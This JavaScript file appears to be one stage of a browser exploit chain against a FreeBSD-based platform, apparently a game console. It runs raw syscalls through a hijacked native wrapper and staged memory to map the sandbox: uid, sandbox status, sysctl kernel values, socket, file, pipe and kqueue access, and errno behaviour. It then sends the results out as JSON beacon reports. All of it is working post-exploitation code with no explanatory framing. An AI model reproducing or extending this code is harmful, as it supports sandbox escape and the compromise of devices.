// v6c (brief 4): single
const KRECON_SHA = '3a9f62c3ff95bc78a66292a1a4526379e0a0d076ccca8a70d1505d6241f671db';
const KRECON_REQUESTS = [];
const KRECON_METAS = [];
function krecon_ename(errno) {
  const names = { 1: 'EPERM', 2: 'ENOENT', 9: 'EBADF', 12: 'ENOMEM', 13: 'EACCES', 14: 'EFAULT', 22: 'EINVAL', 34: 'ERANGE', 47: 'EAFNOSUPPORT', 78: 'ENOSYS' };
  return names[errno] || 'e' + errno;
}
function krecon_mib(values) {
  const mib = malloc(values.length * 4);
  for (let i = 0; i < values.length; i++) write32(mib + i * 4, values[i]);
  return mib;
}
function krecon_req(rax, args, meta, address) {
  const slot = KRECON_METAS.length; // G2: tag = slot id
  if (meta && meta.buf) write32(meta.buf + (meta.tagoff || 0), slot);
  if (meta && meta.size) write32(meta.size, slot);
  KRECON_REQUESTS.push({ rax: rax, address: address || native_context.targets.syscall_wrapper, args: args });
  KRECON_METAS.push(meta);
}
function krecon_probe(mib_values, name) {
  const mib = krecon_mib(mib_values);
  const size = malloc(8);
  krecon_req(SYSCALL.sysctl, [mib, mib_values.length, 0, size, 0, 0], { kind: 'probe', name: name, size: size });
}
function krecon_read(mib_values, buf_size, meta) {
  const mib = krecon_mib(mib_values);
  const buf = malloc(buf_size);
  const size = malloc(8);
  write64(size, buf_size);
  krecon_req(SYSCALL.sysctl, [mib, mib_values.length, buf, size, 0, 0], { kind: meta.kind, name: meta.name, buf: buf, len: buf_size });
  return buf;
}
function krecon_str() {
  krecon_req(0, [], { kind: 'str', name: '' }, native_context.targets.libc_strerror);
}
function krecon_string_arg(text) {
  const bytes = new TextEncoder().encode(String(text));
  const buf = malloc(bytes.length + 1);
  const offset = buf - native_context.stage.backing;
  for (let i = 0; i < bytes.length; i++) stage_view.setUint8(offset + i, bytes[i]);
  stage_view.setUint8(offset + bytes.length, 0);
  return { buf: buf, len: bytes.length };
}
function krecon_build_requests() {
  KRECON_REQUESTS.length = 0;
  KRECON_METAS.length = 0;
  KRECON_METAS.push({ kind: 'val', name: 'pid' });
  KRECON_METAS.push({ kind: 'skip', name: 'notify' });
  krecon_req(SYSCALL.getuid, [], { kind: 'val', name: 'uid' });
  krecon_req(SYSCALL.is_in_sandbox, [], { kind: 'val', name: 'sandbox' });
  krecon_str(); // R3 BEFORE (expect the zero message)
  const fw_name = krecon_string_arg('kern.sdk_version');
  const fw_mib = malloc(8);
  const fw_xlen = malloc(8);
  write64(fw_xlen, 0x70);
  krecon_req(SYSCALL.sysctl, [0x300000000, 2, fw_mib, fw_xlen, fw_name.buf, fw_name.len], { kind: 'val', name: '' });
  krecon_read([1, 1], 0x80, { kind: 'text', name: 'ostype' });
  krecon_read([1, 2], 0x80, { kind: 'text', name: 'osrelease' });
  krecon_read([1, 4], 0x200, { kind: 'text', name: 'version' });
  krecon_req(0, [], { kind: 'val', name: 'celladdr' }, native_context.targets.errno_fn);
  const kern_nodes = [1, 2, 3, 4, 10, 20, 21, 22, 23, 24];
  for (let i = 0; i < kern_nodes.length; i++) {
    krecon_probe([1, kern_nodes[i]], 'kern' + kern_nodes[i]);
    krecon_str();
  }
  krecon_probe([99, 99], 'disc'); // absent node: ENOENT(2) under -errno
  krecon_str();
  krecon_req(SYSCALL.socket, [2, 2, 0], { kind: 'val', name: 'sock4' }); krecon_str();
  krecon_req(SYSCALL.socket, [28, 2, 0], { kind: 'val', name: 'sock6' }); krecon_str();
  krecon_req(SYSCALL.open, [krecon_string_arg('/dev/random').buf, 0, 0], { kind: 'val', name: 'rnd' }); krecon_str();
  krecon_req(SYSCALL.open, [krecon_string_arg('/').buf, 0, 0], { kind: 'val', name: 'root' }); krecon_str();
  const pfd = malloc(8); // the fd pair lands here; Boot 8 O2 patches from it
  krecon_req(SYSCALL.pipe, [pfd], { kind: 'hex', name: 'pipewin', buf: pfd, len: 8 }); krecon_str();
  krecon_req(0x16a, [], { kind: 'val', name: 'kqueue' }); krecon_str();
  krecon_req(SYSCALL.socket, [666, 2, 0], { kind: 'val', name: 'af666' }); krecon_str();
  krecon_str(); // R3 AFTER
  const act_buf = malloc(0x10);
  write64(act_buf, 1); // SIG_IGN
  krecon_req(SYSCALL.sigaction, [12, act_buf, 0], { kind: 'val', name: 'guard' });
  const mask_a = malloc(0x80);
  const rtp_buf = malloc(0x10);
  krecon_req(SYSCALL.cpuset_getaffinity, [1, 2, -1, 0x80, mask_a], { kind: 'hex', name: 'cpusetA', buf: mask_a, len: 0x40 });
  krecon_req(SYSCALL.rtprio_thread, [0, 0, rtp_buf], { kind: 'hex', name: 'rtprio', buf: rtp_buf, len: 0x10 });
  return KRECON_REQUESTS;
}
function krecon_stage_hex(buf, length) {
  const offset = buf - native_context.stage.backing;
  let out = '';
  for (let i = 0; i < length; i++) {
    out += stage_view.getUint8(offset + i).toString(16).padStart(2, '0');
    if (i % 4 === 3) out += ' ';
  }
  return out.trimEnd();
}
function krecon_stage_string(buf, limit) {
  const offset = buf - native_context.stage.backing;
  let out = '';
  for (let i = 0; i < limit; i++) {
    const byte = stage_view.getUint8(offset + i);
    if (!byte) break;
    out += String.fromCharCode(byte);
  }
  return out;
}
function krecon_stage_u32(buf, plus) {
  return stage_view.getUint32(buf - native_context.stage.backing + (plus || 0), true);
}
function krecon_result(index) {
  const low = stage_view.getUint32(RESULT_OFF + index * 8, true);
  const high = stage_view.getUint32(RESULT_OFF + index * 8 + 4, true);
  if (low === CHAIN_SENTINEL_LO && high === CHAIN_SENTINEL_HI) return null;
  return BigInt.asIntN(64, (BigInt(high) << 32n) | BigInt(low));
}
function recon_report() {
  flush_beacons();
  const NUL = '\u0000';
  const strmsg = (ptr) => {
    if (ptr === null || ptr === undefined || ptr <= 0x10000) return null;
    try {
      const s = read_memory(Number(ptr), 24, 'STR');
      return s.slice(0, s.indexOf(NUL)) || null;
    } catch (ignore) { return null; }
  };
  const results = [];
  const named = {};
  for (let i = 0; i < KRECON_METAS.length; i++) {
    const result = krecon_result(i);
    results.push(result);
    if (KRECON_METAS[i].name) named[KRECON_METAS[i].name] = result;
  }
  const str_ptrs = [];
  for (let i = 0; i < KRECON_METAS.length; i++) if (KRECON_METAS[i].kind === 'str') str_ptrs.push(results[i]);
  const before_msg = strmsg(str_ptrs[0]);
  const after_msg = strmsg(str_ptrs[str_ptrs.length - 1]);
  const stale = before_msg === null ? null : before_msg !== 'Success';
  const af = named['af666'];
  let regime;
  if (af === undefined || af === null) regime = 'noaf';
  else if (af <= -2) regime = 'rax';
  else if (af === -1) regime = before_msg !== after_msg && after_msg !== null ? 'cell' : 'dead';
  else regime = 'fd';
  const fd = (v) => (v !== undefined && v !== null && v >= 0 ? 1 : 0);
  const caps = { socket: fd(named['sock4']) | fd(named['sock6']), file: fd(named['rnd']) | fd(named['root']), pipe: fd(named['pipewin']), kqueue: fd(named['kqueue']), fstat: 0, echo: 0 };
  if (regime === 'rax') caps.errno_regime = 'rax';
  else if (regime === 'cell') caps.errno_regime = 'cell';
  const classify = (n) => (n === 1 ? 'sandbox-blocked' : n === 78 ? 'absent' : n === 22 ? 'alive-and-reachable' : n === 14 ? 'pointer-form' : 'verbatim');
  const detail = [];
  for (let i = 0; i < KRECON_METAS.length; i++) {
    const meta = KRECON_METAS[i];
    if (meta.kind === 'skip') continue;
    const result = results[i];
    const item = { s: i };
    if (meta.name) item.n = meta.name;
    if (result === null) { item.r = 'NOTEXEC'; detail.push(item); continue; }
    const signed = Number(result);
    item.r = signed;
    if (signed < 0) {
      item.e = -signed;
      item.en = krecon_ename(-signed);
      if (regime === 'rax') item.cls = classify(-signed);
    }
    if (meta.kind === 'str') item.m = strmsg(result);
    if (meta.buf || meta.size) {
      const win = meta.buf || meta.size;
      item.h = krecon_stage_hex(win, Math.min(meta.len || 8, 64));
      item.t = krecon_stage_u32(win, meta.tagoff || 0); // B4: tag survives failure
      if (signed >= 0) {
        if (meta.kind === 'text') item.v = krecon_stage_string(meta.buf, 80);
        if (meta.kind === 'u32') item.v = krecon_stage_u32(meta.buf, 0);
        if (meta.kind === 'probe') {
          const offset = meta.size - native_context.stage.backing;
          const size = Number(stage_view.getUint32(offset, true));
          item.v = 'ok' + (size ? ':sz' + size : '');
        }
      }
    }
    detail.push(item);
  }
  const body = {
    rev: 'v6c', sha: KRECON_SHA, batch: KRECON_METAS.length, regime: regime, stale: stale,
    cell: { before: before_msg, after: after_msg },
    af666: af === undefined || af === null ? null : Number(af),
    caps: caps, d: detail,
  };
  let json = JSON.stringify(body);
  if (json.length > 6000) {
    for (let i = 0; i < detail.length; i++) delete detail[i].h;
    body.d = body.d.slice(0, 40); // front-loaded fields survive truncation
    json = JSON.stringify(body);
  }
  beacon('KRECON-REPORT', json);
  flush_beacons();
  beacon('KRECON-DONE', 'batch=' + KRECON_METAS.length + '|regime=' + regime + '|stale=' + stale);
  flush_beacons();
}
//                                                    